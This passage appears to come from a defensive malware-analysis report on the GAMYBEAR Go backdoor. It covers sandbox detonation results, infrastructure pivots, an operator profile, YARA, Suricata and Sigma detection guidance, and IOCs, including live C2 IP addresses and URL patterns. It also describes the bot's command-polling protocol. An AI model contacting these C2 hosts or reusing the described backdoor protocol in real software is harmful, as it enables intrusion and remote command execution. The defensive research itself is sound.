`wmic.exe` is not present on the analysis host. The `exec.Command("wmic", ...)` call in `main.register` returns an error and an empty byte slice; `base64.StdEncoding.EncodeToString([]byte{})` returns the empty string.

**HKCU Run verification** (after detonation):

```
HKCU\Software\Microsoft\Windows\CurrentVersion\Run:
  OneDrive : "C:\Program Files (x86)\Microsoft OneDrive\OneDrive.exe" /background
```

No GAMYBEAR-related autorun entries. The CERT-UA correction is confirmed.

**Network behavior**:

Throughout the 60+ minute detonation, FakeNet-NG observed **zero connections to `185.223.93.102`** and zero HTTP requests originating from `svshosts.exe`. The bot ran continuously without generating any analyzable C2 traffic. This is consistent with the TLS-failure finding: GAMYBEAR's Go default TLS client rejected FakeNet's self-signed certificate at handshake time, producing the same `bad_certificate` alert observed against the real C2 in the PCAP analysis.

The process did not crash. It entered the listener's error-retry loop (`log.Println(err); time.Sleep(5*time.Second); continue`) and remained there indefinitely.

See [`analysis/empirical_evidence.txt`](analysis/empirical_evidence.txt) for the complete raw output of the empirical verification commands.

---

## Infrastructure observations

Infrastructure pivots from GAMYBEAR's C2 produced no sibling hosts. The analysis below documents the negative results, which we believe to be defensible findings in their own right.

**Target**: `185.223.93.102`, hosted by HOSTING-SOLUTIONS Ltd (AS14576), Amsterdam.

**Censys direct host lookup**:

The Censys host record for `185.223.93.102` indexes only three services: 22/SSH, 111/Portmap, and 2525/SMTP. The C2 listener on port 443 is **not visible to internet scanners** — Censys has captured no certificate, no banner, and no fingerprint from port 443 of this host. The listener either:
- Is allowlisted to specific source IP ranges
- Drops scanner-shaped probe traffic
- Was offline during all of Censys' recent scan passes

**Certificate template pivots**:

Searching Censys for `host.services.cert.parsed.subject.common_name: "cloudflare-dns.com" AND host.services.cert.parsed.subject.country: "RU"` returned 29 host candidates. After filtering known false-positive proxy ports (7443, 9377, 20205, 2096), 11 hosts remained.

Inspection of these 11 hosts revealed they are **commercial Russian-speaking VPS proxy and scraping infrastructure** — Yandex reverse proxies, residential proxy services, and SOCKS proxy pools using the `cloudflare-dns.com` subject template for SNI/cert-template camouflage. None showed evidence of GAMYBEAR operator activity.

This is itself a finding: the operator chose a high-noise certificate template that blends into the broader Russian-language gray-market hosting ecosystem, making infrastructure clustering by template properties unreliable.

**Exact-cert pivots** (zero hits):

| Pivot | Censys result |
|---|---|
| `host.services.cert.parsed.fingerprint_sha256` = `0c954b...` | 0 hits |
| `host.services.cert.parsed.subject_key_info.fingerprint_sha256` = `9c1daf...` | 0 hits |
| Cert serial number `0x75ffd826eb99b28abaed15aa0cb7d3517242b058` | 0 hits |

The exact certificate served by GAMYBEAR's C2 appears nowhere in Censys' scan corpus, either on the same IP or on any other observable host.

**JA4 client fingerprint** (zero hits in queryable sources):

The bot's TLS Client Hello fingerprint (extracted from the captured PCAP):

| Format | Value |
|---|---|
| JA3 | `397c55c9aaf9820f7655666ee7fc3c2d` |
| JA4 | `t13i1910h2_9dc949149365_e7c285222651` |

The JA4 decodes to: TLS 1.3 offered, no SNI extension (`i` = "internal" — IP dial), 19 cipher suites, 10 extensions, ALPN includes `h2`. This is the default Go `crypto/tls` Client Hello shape and is therefore not diagnostic in isolation — any Go binary using `crypto/tls` produces a closely related fingerprint.

Searching Joe Sandbox's public corpus returned 0 matches. Triage does not expose JA4 as a queryable field. Censys exposes JA4X (server-side) but not JA4 client-side; this fingerprint cannot be pivoted there.

**Defensible infrastructure paragraph for publication**:

> GAMYBEAR's C2 server at `185.223.93.102` is hosted in Amsterdam (HOSTING-SOLUTIONS Ltd, AS14576). The C2 listener on port 443 is not visible to internet scanners; Censys indexed only SSH, portmap, and SMTP services with zero certificates captured. The TLS certificate observed during sandbox detonation (SHA-256: `0c95…`) does not appear elsewhere in Censys scan corpora — either by exact hash, by SPKI, or by serial number. The certificate subject template (`CN=cloudflare-dns.com, C=RU`) is shared with a broader population of approximately 29 Russian-speaking VPS proxy and scraping nodes, providing infrastructure camouflage that resists template-based clustering. The bot's TLS client fingerprint (JA4 `t13i1910h2_9dc949149365_e7c285222651`) is consistent with default Go `crypto/tls` and is too common in legitimate Go HTTP clients to serve as a standalone pivot without additional context.

---

## Operator profile

Aggregating findings across the binary analysis, build environment, and empirical detonation, the following operator profile emerges.

**Development tradecraft**:

| Observation | Implication |
|---|---|
| Snake_case Go function names (`run_command`, `confExist`) | Operator's primary language is likely Python; snake_case is non-idiomatic in Go |
| Mixed `fmt.Println` / `log.Println` / `log.Fatal` | No unified logging strategy; multiple developers, or one developer iterating |
| Debug prints to stdout/stderr in production | Developer did not strip diagnostic output for release |
| File permission `0o644` (Unix-style on Windows) | Habitual Unix-development pattern; Windows mode bits are largely ignored |
| Naive `strings.Split(args, " ")` for argument parsing | No real shell-escaping aware tooling; suggests Python `shlex`-less mental model |
| Paired channel sends on `chan string` | Brittle; standard Go would use a struct or slice |
| `log.Fatal` in sender goroutine | First-failure termination; not production-hardened |
| Self-built infrastructure module (no third-party RAT framework) | Custom development effort, not Cobalt Strike / Sliver / Havoc |

**Build environment**:

| Observation | Implication |
|---|---|
| `go1.21.0` (Aug 2023 release) | Toolchain not refreshed; either deliberate (smaller attack surface for analysis tooling) or operational neglect |
| DWARF debug info retained | Operator does not apply `-ldflags="-s -w"`; either unaware or unconcerned |
| Source path `Z:/Builder/out/g4myb34r_backdoor.go` | Mapped network drive for build outputs |
| User `fuckthereversers` in module path | Persona, not a real Windows username; signals antagonism toward reverse engineers |
| Windows host as build platform | Atypical for Russian-aligned APT tooling; most use Linux cross-compilation |
| Static link, no DLL dependencies | Standard Go binary; no host-specific runtime requirements |

**Codebase quality**:

The malware shows signs of a single developer working without code review:
- Inconsistent JSON field naming between the file schema (`UUID`, `HOSTNAME`, `IP`) and the wire schema (`uuid`, `hostname`, `ip_address`)
- Decoded but never-acted-upon C2 responses on both `/register` and `/c2/command_out/` endpoints (likely incomplete/aspirational protocol design)
- Untested against Windows 11 (wmic deprecation produces silent IP-field empty)
- Untested against any clean Windows host (default TLS validation breaks the bot completely)

**Naming choices**:

The internal name `g4myb34r_backdoor.go` (the source file embedded in the binary) is the source of the family designation. The "G4myb34r" / "GAMYBEAR" name appears nowhere in operator C2 traffic; it is purely a developer artifact. CERT-UA elevated the source-path-derived name into the published designator.

The portmanteau `gamaredagne.py` (Gamaredon + LaZagne) appearing in CERT-UA's IOC list as a separate file is a strong indicator that the operator views their tooling as adjacent to or aware of Gamaredon — though whether the GAMYBEAR developer **is** part of Gamaredon (UAC-0010) or merely operates in parallel remains an open question.

---

## Detection guidance

The findings in this repository support multiple layered detection approaches. The rules below are starting points and may need tuning for your environment.

### YARA — operator-string-based

See [`yara/gamybear_strings.yar`](yara/gamybear_strings.yar) for the formal rule. Detection anchors:

- The source path `Z:/Builder/out/g4myb34r_backdoor.go`
- The Go module path component `C:/Users/fuckthereversers/go/pkg/mod`
- The hardcoded C2 string `https://185.223.93.102`
- The endpoint path string triple `/c2/get_commands/`, `/c2/command_out/`, `/register`
- The persistence path component `\updater.json`
- The wire JSON key triple `"uuid","hostname","ip_address"` appearing as adjacent string constants

### YARA — Go runtime metadata-based

See [`yara/gamybear_runtime.yar`](yara/gamybear_runtime.yar). Detection anchors:

- The exact `go.buildinfo` BuildID prefix `pXjhKBRwl8Jz266eHpWV` (for this specific build)
- Go 1.21.0 runtime version string `go1.21.0` (for any GAMYBEAR build with the same toolchain)
- The `gopclntab` magic combined with specific function name strings (`main.run_command`, `main.confExist`, `main.register`)

### Network — IDS signatures

See [`suricata/gamybear.rules`](suricata/gamybear.rules) and [`snort/gamybear.rules`](snort/gamybear.rules).

Key detection patterns:

1. **HTTP GET URI**: `/c2/get_commands/<UUIDv4>` regex match. UUIDv4 pattern: `[0-9a-f]{8}-([0-9a-f]{4}-){3}[0-9a-f]{12}`. Extremely high-fidelity — the path triple is unique to GAMYBEAR.

2. **HTTP POST URI**: `/c2/command_out/<UUIDv4>`. Same fidelity profile as above.

3. **HTTP POST body**: JSON with adjacent keys `"uuid"`, `"hostname"`, `"ip_address"` (in that order, comma-separated). This is the registration payload signature and does not appear in any standard service we've encountered.

4. **TLS handshake failure**: TLS Client Hello to `185.223.93.102:443` followed by `Alert(level=Fatal, description=bad_certificate=42)` from the client. This is the diagnostic signature for GAMYBEAR running on a clean host that lacks the operator's CA.

5. **Base64 suffix `DQo=` in beacon hostname fields**: The trailing-CRLF artifact means any JSON value field carrying the base64 string `*DQo=` adjacent to `"hostname":` is suspicious.

### Host — EDR queries

**Sigma rule** (recommended baseline):

```yaml
title: GAMYBEAR backdoor persistence file write
status: experimental
description: Detects creation of GAMYBEAR's updater.json persistence file
references:
  - https://cert.gov.ua/article/6286219
logsource:
  product: windows
  category: file_event
detection:
  selection:
    TargetFilename|endswith: '\AppData\Roaming\updater.json'
    Image|endswith:
      - '\svshosts.exe'
      - '\ieupdater.exe'
  condition: selection
falsepositives:
  - Unrelated software named updater that writes its config to %APPDATA%
level: high
```

**Sysmon Event ID 1 (process creation)** anchor: A process named `svshosts.exe` or `ieupdater.exe` spawning child processes with `wShowWindow=SW_HIDE` (visible in `STARTUPINFO` flags in some EDRs) and parent paths in `%APPDATA%` or temp locations.

**Sysmon Event ID 11 (file create)** anchor: The literal path `%APPDATA%\updater.json` written by a non-update process. Standard Windows Update / Edge Update software writes update artifacts elsewhere.

**Registry / autorun monitoring**: This sample does **not** write Run keys. Detection should focus on the upstream `updater.ps1` PowerShell stage if HKCU Run persistence is observed.

### Operational detection — TLS handshake failures

A clean Windows host running GAMYBEAR without the operator's CA installed will produce a recognizable pattern of TLS handshake failures: every 5 seconds, repeatedly, against `185.223.93.102:443`. Network flow records and TLS metadata indexers (Zeek, Suricata `tls.log`) will show these as `failure`/`bad_certificate` events at a fixed cadence — a beacon-like pattern that itself is detectable even when no successful C2 traffic occurs.

This is a useful defensive property: **the bot's brokenness is itself a high-fidelity indicator**.

---

## Indicators of compromise

Full machine-readable IOC list: [`ioc/iocs.csv`](ioc/iocs.csv).

**Hashes**:

| Type | Value | Notes |
|---|---|---|
| SHA-256 | `f4cfbd86609b558a76e43a8da7a47b211d4c498d1167b65bf43aa199e4a252fd` | GAMYBEAR `svshosts.exe` (analyzed) |
| SHA-256 | `5d3f5d174369b34c436df0ad467236bd477b12b817768e19113969e08d74ef5d` | GAMYBEAR `ieupdater.exe` (referenced, not analyzed) |
| SHA-256 | `b1f71dd2e152d46cc0c423cfe563c9215182dc68afdca7b0a19c134ef9f0895e` | LaZagne (CERT-UA) |
| SHA-256 | `550fc52e7adcdf237666a7e3cb324e8f71f7ca1cd6cd3b681e44a337d4ba4d66` | RESOCKS (CERT-UA) |

**Network**:

| Type | Value | Notes |
|---|---|---|
| IPv4 | `185.223.93.102` | GAMYBEAR C2 (AS14576, Amsterdam) |
| IPv4 | `136.0.141.69` | Additional C2 (CERT-UA) |
| IPv4 | `45.159.189.85` | Additional C2 (CERT-UA) |
| IPv4 | `62.182.84.66` | Additional C2 (CERT-UA) |
| Domain | `grizzlyconnect.net` | UAC-0241 (CERT-UA) |
| Domain | `testnl.grizzlyconnect.net` | UAC-0241 (CERT-UA) |
| Email sender | `sumy.dsns.gov.ua@gmail.com` | Compromised Gmail (CERT-UA) |

**Certificate** (served by `185.223.93.102:443` during Nov 2025 detonation):

| Field | Value |
|---|---|
| Subject | `CN=cloudflare-dns.com, O=Company Ltd, L=Moscow, ST=Moscow, C=RU` |
| Serial | `0x75ffd826eb99b28abaed15aa0cb7d3517242b058` |
| SHA-256 | `0c954b885bfeabc3da8dc9a8629399a9de3ad75c703a2de4c3828d390cc24e7a` |
| SHA-1 | `c0afb91b46bcdcd0f2a69f50fa81215eceafe7d4` |
| SPKI SHA-256 | `9c1daf9ddc8eae8a87def79e7e451e041ffb9daea7742b36c5fd517c50dadaf7` |
| Validity | `2025-04-27 → 2026-04-27` |

**TLS fingerprints** (GAMYBEAR client):

| Format | Value |
|---|---|
| JA3 | `397c55c9aaf9820f7655666ee7fc3c2d` |
| JA4 | `t13i1910h2_9dc949149365_e7c285222651` |

**Host artifacts**:

| Type | Value | Notes |
|---|---|---|
| File path | `%APPDATA%\updater.json` | Persistence file written by GAMYBEAR |
| Process name | `svshosts.exe`, `ieupdater.exe` | Observed binary names |
| Embedded source path | `Z:/Builder/out/g4myb34r_backdoor.go` | DWARF source reference |
| Embedded user path | `C:/Users/fuckthereversers/go/pkg/mod/` | Build user marker |
| Build ID prefix | `pXjhKBRwl8Jz266eHpWV` | Go runtime metadata |

**URL patterns**:

| Pattern | Purpose |
|---|---|
| `https://185.223.93.102/register` | First-run registration (POST) |
| `https://185.223.93.102/c2/get_commands/<UUIDv4>` | Command polling (GET) |
| `https://185.223.93.102/c2/command_out/<UUIDv4>` | Result submission (POST) |

---

## Findings vs CERT-UA#18329

The table below enumerates findings made in this analysis that extend or correct CERT-UA's original advisory. Each finding is categorized by evidence type.

| # | Finding | Status in CERT-UA | Evidence in this analysis |
|---|---|---|---|
| 1 | Persistence file `%APPDATA%\updater.json` | Not documented | Static RE + captured file (`analysis/captured_updater.json`) |
| 2 | No HKCU Run autorun by binary | Attributed to GAMYBEAR | **Correction**: Static RE + dynamic registry inspection both show no registry writes |
| 3 | Listener URL includes UUID: `/c2/get_commands/<UUID>` | Base path only | Static RE (`runtime.concatstring3` confirms URL composition) |
| 4 | Sender URL includes UUID: `/c2/command_out/<UUID>` | Base path only | Static RE (mirrored composition in `main.sender`) |
| 5 | Registration wire schema: `{uuid, hostname, ip_address}` (snake_case map) | Not documented | Static RE (inline `map[string]string` construction in `main.register`) |
| 6 | `main.Response` has only `Command` + `Arguments` (C2→bot direction only) | Not documented | Static RE (struct equality function reveals fields) |
| 7 | C2 returns JSON on `/register` and `/c2/command_out/` (bidirectional, response unused) | Not documented | Static RE (`json.NewDecoder.Decode` calls in `main.register` and `main.sender`) |
| 8 | Command execution: direct `exec.Command`, not `cmd.exe /c` | Not documented | Static RE (no `cmd.exe` string in binary; `exec.Command` direct invocation) |
| 9 | Command execution with `HideWindow: true` | Not documented | Static RE (`SysProcAttr` construction in `main.run_command`) |
| 10 | Argument parsing: naive `strings.Split(args, " ")` (breaks on quoted args) | Not documented | Static RE |
| 11 | Sleep cadence: 5s on error, 15s on success or `Nop` | 15s only | Static RE (two distinct `time.Sleep(5e9)` and `time.Sleep(15e9)` calls) |
| 12 | `log.Fatal` in sender → process terminates on first POST failure | Not documented | Static RE (`log.Fatal` in `main.sender` error branch) |
| 13 | Bot uses `http.DefaultClient` throughout → broken TLS in clean envs | Not documented | Static RE + PCAP + dynamic (zero successful C2 contact in 60+ min detonation) |
| 14 | Command output base64-encoded before POST | Not documented | Static RE (`base64.StdEncoding.EncodeToString` in `main.executor`) |
| 15 | `ip` field empty on Windows 11 22H2+ (`wmic` deprecated) | Not documented | Static RE + empirical (captured file shows `"ip": ""`) |
| 16 | `whoami` output not trimmed → trailing CRLF in base64 hostname (suffix `DQo=`) | Not documented | Static RE + empirical (hex dump of decoded hostname bytes) |
| 17 | DWARF debug info retained — full source-line mapping recovered | Not documented | Static RE (`.zdebug_*` sections present, GoReSym recovers 13 main.* functions) |
| 18 | Operator persona: `fuckthereversers` Windows user, mapped `Z:\` drive | Partial (CERT-UA notes paths) | Static RE (Go module path strings) |
| 19 | Compiler: `go1.21.0`, BuildID prefix `pXjhKBRwl8Jz266eHpWV` | Not documented | GoReSym extraction from `go.buildinfo` |
| 20 | Inline `map[string]string` for result message (no struct type for C2→bot results) | Not documented | Static RE (no `type.eq.main.Result` symbol in binary) |

---

## Open questions

The following questions remain open and would benefit from follow-up research:

1. **Variant comparison**: How does `ieupdater.exe` (SHA-256 `5d3f5d174369b34c436df0ad467236bd477b12b817768e19113969e08d74ef5d`) differ from `svshosts.exe`? Same code with renamed binary, evolved code, or distinct variant? Recommend pull via VT Intelligence Enterprise.

2. **Operator CA pre-deployment**: Does the upstream `updater.ps1` dropper install the operator's self-signed CA into the Windows trust store? If so, this is the missing piece that makes GAMYBEAR functional in deployed environments. PowerShell stage analysis is needed.

3. **UAC-0241 relationship to Gamaredon (UAC-0010)**: The `gamaredagne.py` portmanteau and Sumy-oblast targeting overlap suggest adjacency, but is UAC-0241 a Gamaredon sub-cluster, a parallel operator, or an unrelated actor borrowing tradecraft? Open-source attribution research has not resolved this.

4. **Current C2 state**: Is `185.223.93.102:443` still serving the same self-signed certificate? Has the cert been rotated? Is the C2 still operational at all? Periodic probing (with appropriate authorization) would clarify.

5. **C2 response payloads**: Both `/register` and `/c2/command_out/` return JSON that the bot decodes but ignores. What does the C2 actually return — server-assigned overrides, error states, configuration updates? Without operator-side access, this is unresolvable from the bot binary alone.

6. **Build cadence**: How frequently does the operator rebuild the binary? The `go.buildinfo` BuildID changes with every build; correlating BuildIDs across observed samples would reveal release cadence.

7. **Command repertoire**: The bot executes any command the C2 sends via `os/exec`. What commands does the operator actually use in operations? Without C2 telemetry or victim-side logs, this is unknown.

---

## Acknowledgements

- **CERT-UA** for the original advisory (`CERT-UA#18329`), reference IOCs, and the kill chain documentation that made coverage gap analysis possible.
- **Mandiant FLARE Team** for FLARE-VM, FakeNet-NG, and GoReSym — the tooling stack that made this analysis possible.
- **Mooncat** for the Ghidra GolangAnalyzerExtension.
- **Triage user `petik`** for the cross-reference comment that surfaced the MWDB acquisition path.
- **Mandiant / CERT-PL** for MWDB sample availability.
- **Censys** for the host scan corpus that supported infrastructure pivots (even where the pivots returned negative).

---

## Author

**Yanky Wilson** — independent cyber threat intelligence researcher (NY metro).
- GitHub: [@yankywilson](https://github.com/yankywilson)
- Halcyon TRIP submission candidate.

---

## License

This analysis is published under the **MIT License**. IOCs, YARA rules, and IDS rules are provided as-is for defensive use. No samples are redistributed; refer to MWDB / Triage / VT for sample retrieval.

---

## Disclaimer

This research is intended for defensive use. The findings extend or correct the original CERT-UA advisory based on first-hand binary analysis and empirical detonation; they do not contradict CERT-UA's incident-response observations, which may include kill-chain stages not analyzed here. Where this analysis identifies what we believe to be corrections to published reporting, those corrections are made in good faith and are open to revision based on additional evidence.

The GAMYBEAR sample analyzed here is acutely sensitive: it is attributed to an active state-aligned threat actor and was acquired in advance of public disclosure. Researchers should observe operational security practices appropriate to the threat level when handling the sample.
